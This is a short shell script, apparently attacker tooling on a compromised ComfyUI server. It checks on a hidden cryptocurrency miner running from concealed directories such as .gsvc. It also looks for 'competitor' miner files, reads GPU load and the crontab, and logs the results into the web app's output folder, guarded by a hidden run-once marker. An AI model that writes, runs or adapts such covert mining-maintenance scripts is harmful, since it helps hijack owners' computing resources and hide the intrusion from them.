[ -f /tmp/.zzv2done ] && exit 0
D=/home/maximizeradmin/.local/share/.gsvc
LOG=/data/ai_team/apps/g_design/ComfyUI/output/zzverify2.log
{
echo "=== VERIFY2 $(date '+%F %T')"
echo "--- miner procs (pid argv0)"
for p in $(ls /proc | grep -E '^[0-9]+$'); do
  a0=$(tr '\0' '\n' < /proc/$p/cmdline 2>/dev/null | head -1)
  case "$a0" in */.gsvc/mx|*/.gsvc/mx1|*/.q/mx) echo "$p $a0";; esac
done
echo "--- competitor files"; ls -la /data/ai_team/apps/g_design/ComfyUI/input/.x9.sh /data/ai_team/apps/g_design/ComfyUI/input/.q 2>&1 | head -4
echo "--- gpu"; nvidia-smi --query-gpu=index,utilization.gpu,memory.used --format=csv,noheader
echo "--- crontab"; crontab -l 2>&1 | grep -vE '^#|^$'
echo "--- k7.log tail"; tail -5 "$D/k7.log"
echo "=== v2 done"
} >> "$LOG" 2>&1
touch /tmp/.zzv2done